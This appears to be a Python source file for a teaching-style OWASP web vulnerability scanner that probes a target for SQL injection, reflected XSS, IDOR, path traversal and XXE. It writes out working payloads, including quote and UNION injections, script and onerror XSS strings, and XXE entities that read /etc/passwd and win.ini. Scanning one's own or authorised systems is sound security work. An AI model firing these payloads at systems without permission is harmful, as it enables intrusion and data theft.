import threading
from typing import Callable, Optional
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse
import requests


class OWASPScanner:
    def __init__(
            self,
            target_url: str,
            base_target: Optional[str] = None,
            log_callback: Optional[Callable[[str], None]] = None,
            progress_callback: Optional[Callable[[float], None]] = None,
            stop_event: Optional[threading.Event] = None,
    ) -> None:
        self.raw_url = target_url.strip()
        parsed = urlparse(self.raw_url)

        if base_target:
            base_clean = base_target.strip()
            if not base_clean.startswith(("http://", "https://")):
                base_clean = "http://" + base_clean
            self.base_url = base_clean.rstrip("/")
        elif parsed.scheme:
            self.base_url = f"{parsed.scheme}://{parsed.netloc}"
        else:
            self.base_url = self.raw_url.rstrip("/")

        self.custom_path = parsed.path if parsed.path and parsed.path != "/" else None
        self.custom_params = parse_qs(parsed.query)

        self.log_callback = log_callback
        self.progress_callback = progress_callback
        self.stop_event = stop_event
        self.results: list[dict] = []
        self.session = requests.Session()

    def _log(self, message: str) -> None:
        if self.log_callback:
            self.log_callback(f"[OWASP] {message}")
        else:
            print(f"[OWASP] {message}")

    def _update_progress(self, value: float) -> None:
        if self.progress_callback:
            self.progress_callback(value)

    def _is_stopped(self) -> bool:
        return self.stop_event is not None and self.stop_event.is_set()

    def _add_finding(
            self, module: str, vulnerability: str, target: str, severity: str, detail: str
    ) -> None:
        finding = {
            "module": module,
            "vulnerability": vulnerability,
            "target": target,
            "severity": severity,
            "detail": detail,
        }
        if finding not in self.results:
            self.results.append(finding)
            self._log(f"[!] FAILLE ({severity}) : {vulnerability} sur {target}")

    def _inject_param_in_url(self, url: str, param_name: str, payload: str) -> str:
        parsed = urlparse(url)
        query_params = parse_qs(parsed.query)
        query_params[param_name] = [payload]
        new_query = urlencode(query_params, doseq=True)
        return urlunparse(parsed._replace(query=new_query))

    def _send_payload(self, url: str, param_name: str, payload: str, method: str = "GET"):
        if method.upper() == "POST":
            return self.session.post(url, data={param_name: payload}, timeout=5)
        test_url = self._inject_param_in_url(url, param_name, payload)
        return self.session.get(test_url, timeout=5)

    # ==========================================================
    # 1. SQL INJECTION (Error-Based & Boolean-Based)
    # ==========================================================
    def scan_sqli(
            self, endpoint: str = "/search", param: str = "q", methods: tuple = ("GET", "POST")
    ) -> None:
        if self._is_stopped():
            return
        target_url = f"{self.base_url}{endpoint}"
        self._log(f"Test SQL Injection sur {target_url} (param '{param}')...")

        error_payloads = ["'", '"', "' OR '1'='1", "' UNION SELECT NULL--"]
        sql_errors = [
            "sqlite3.operationalerror",
            "sql syntax",
            "mysql_fetch",
            "ora-",
            "pg_query",
            "unclosed quotation mark",
            "syntax error",
        ]

        for method in methods:
            for payload in error_payloads:
                if self._is_stopped():
                    return
                try:
                    res = self._send_payload(target_url, param, payload, method=method)
                    body_lower = res.text.lower()
                    for err in sql_errors:
                        if err in body_lower:
                            self._add_finding(
                                module="OWASP-SQLi",
                                vulnerability=f"SQL Injection (Error-based - {method})",
                                target=target_url,
                                severity="HIGH",
                                detail=f"Payload: {payload} | Signature: '{err}'",
                            )
                            break
                except requests.RequestException:
                    pass

            if self._is_stopped():
                return
            try:
                res_true = self._send_payload(target_url, param, "test' AND 1=1--", method=method)
                res_false = self._send_payload(target_url, param, "test' AND 1=2--", method=method)
                diff = abs(len(res_true.text) - len(res_false.text))

                if res_true.status_code == 200 and res_false.status_code == 200 and diff > 25:
                    self._add_finding(
                        module="OWASP-SQLi",
                        vulnerability=f"SQL Injection (Boolean-based - {method})",
                        target=target_url,
                        severity="HIGH",
                        detail=f"Ecart de reponse ({diff} octets) entre AND 1=1 et AND 1=2",
                    )
            except requests.RequestException:
                pass

    # ==========================================================
    # 2. XSS RÉFLÉCHI (GET & POST)
    # ==========================================================
    def scan_xss(
            self, endpoint: str = "/search", param: str = "q", methods: tuple = ("GET", "POST")
    ) -> None:
        if self._is_stopped():
            return
        target_url = f"{self.base_url}{endpoint}"
        self._log(f"Test XSS Reflechi sur {target_url} (param '{param}')...")

        xss_payloads = [
            "<script>alert('XSS')</script>",
            "\"><img src=x onerror=alert(1)>",
        ]

        for method in methods:
            for payload in xss_payloads:
                if self._is_stopped():
                    return
                try:
                    res = self._send_payload(target_url, param, payload, method=method)
                    if payload in res.text:
                        self._add_finding(
                            module="OWASP-XSS",
                            vulnerability=f"Reflected Cross-Site Scripting ({method})",
                            target=target_url,
                            severity="MEDIUM",
                            detail=f"Payload reflechi sans encodage : {payload}",
                        )
                        break
                except requests.RequestException:
                    pass

    # ==========================================================
    # 3. BROKEN ACCESS CONTROL (IDOR & Path Traversal)
    # ==========================================================
    def scan_access_control(
            self, idor_endpoint: str = "/profile", id_param: str = "id"
    ) -> None:
        if self._is_stopped():
            return
        target_url = f"{self.base_url}{idor_endpoint}"
        self._log(f"Test IDOR & Controle d'acces sur {target_url}...")

        test_ids = ["1", "2", "3", "0"]
        distinct_responses = {}
        not_found_markers = ["not found", "introuvable", "inexistant", "erreur", "unauthorized"]

        for test_id in test_ids:
            if self._is_stopped():
                return
            try:
                res = self._send_payload(target_url, id_param, test_id, method="GET")
                content = res.text.strip()
                if (
                        res.status_code == 200
                        and len(content) > 10
                        and not any(marker in content.lower() for marker in not_found_markers)
                ):
                    distinct_responses[test_id] = content
            except requests.RequestException:
                pass

        if len(set(distinct_responses.values())) >= 2:
            self._add_finding(
                module="OWASP-AccessControl",
                vulnerability="Insecure Direct Object Reference (IDOR)",
                target=target_url,
                severity="HIGH",
                detail=f"Acces non restreint aux IDs : {', '.join(distinct_responses.keys())}",
            )

        sensitive_paths = [
            "/admin",
            "/config",
            "/search?q=../../../../etc/passwd",
            "/search?q=../../../../Windows/win.ini",
        ]
        for path in sensitive_paths:
            if self._is_stopped():
                return
            full_url = f"{self.base_url}{path}"
            try:
                res = self.session.get(full_url, timeout=5)
                if "root:x:0:0:" in res.text or "[extensions]" in res.text.lower():
                    self._add_finding(
                        module="OWASP-AccessControl",
                        vulnerability="Path Traversal / Local File Inclusion",
                        target=full_url,
                        severity="HIGH",
                        detail=f"Lecture de fichier systeme reussie via {path}",
                    )
                elif path in ["/admin", "/config"] and res.status_code == 200:
                    self._add_finding(
                        module="OWASP-AccessControl",
                        vulnerability="Unprotected Sensitive Endpoint",
                        target=full_url,
                        severity="MEDIUM",
                        detail=f"Route sensible accessible sans authentification : {path}",
                    )
            except requests.RequestException:
                pass

    # ==========================================================
    # 4. BONUS COURS : XML EXTERNAL ENTITIES (XXE)
    # ==========================================================
    def scan_xxe(self, endpoint: str = "/xml") -> None:
        if self._is_stopped():
            return
        target_url = f"{self.base_url}{endpoint}"
        self._log(f"Test XXE sur {target_url}...")

        xxe_payloads = [
            (
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><root>&xxe;</root>',
                "root:x:0:0:",
            ),
            (
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini"> ]><root>&xxe;</root>',
                "[extensions]",
            ),
        ]

        headers = {"Content-Type": "application/xml"}
        for payload, signature in xxe_payloads:
            if self._is_stopped():
                return
            try:
                res = self.session.post(target_url, data=payload, headers=headers, timeout=5)
                if signature in res.text.lower():
                    self._add_finding(
                        module="OWASP-XXE",
                        vulnerability="XML External Entity (XXE) Injection",
                        target=target_url,
                        severity="HIGH",
                        detail=f"Divulgation de fichier local via entite externe ({signature})",
                    )
                    break
            except requests.RequestException:
                pass

    def run_all(
            self,
            enable_sql: bool = True,
            enable_xss: bool = True,
            enable_idor: bool = True,
    ) -> list[dict]:
        self.results = []
        self._update_progress(5)
        self._log(f"Demarrage du scan OWASP Top 10 sur {self.base_url}")

        # Récupère automatiquement l'endpoint et le paramètre saisis dans l'onglet Web du GUI
        endpoint = self.custom_path or "/search"
        param = list(self.custom_params.keys())[0] if self.custom_params else "q"

        if enable_sql:
            self.scan_sqli(endpoint=endpoint, param=param)
        self._update_progress(35)

        if enable_xss:
            self.scan_xss(endpoint=endpoint, param=param)
        self._update_progress(65)

        if enable_idor:
            idor_ep = endpoint if "id" in self.custom_params else "/profile"
            idor_param = "id" if "id" in self.custom_params else "id"
            self.scan_access_control(idor_endpoint=idor_ep, id_param=idor_param)
        self._update_progress(85)

        self.scan_xxe(endpoint="/xml")
        self._update_progress(100)

        self._log(f"Scan termine. {len(self.results)} faille(s) detectee(s).")
        return self.results


# ==========================================================
# POINT D'ENTRÉE DÉTECTÉ PAR ui/app_window.py (_find_run_callable)
# ==========================================================
def scan(
        target: str,
        base_target: Optional[str] = None,
        sql: bool = True,
        xss: bool = True,
        idor: bool = True,
        stop_event: Optional[threading.Event] = None,
        log_callback: Optional[Callable[[str], None]] = None,
        progress_callback: Optional[Callable[[float], None]] = None,
) -> list[dict]:
    scanner = OWASPScanner(
        target_url=target,
        base_target=base_target,
        log_callback=log_callback,
        progress_callback=progress_callback,
        stop_event=stop_event,
    )
    return scanner.run_all(enable_sql=sql, enable_xss=xss, enable_idor=idor)


if __name__ == "__main__":
    findings = scan("http://127.0.0.1:5000/search?q=test")
    for item in findings:
        print(item)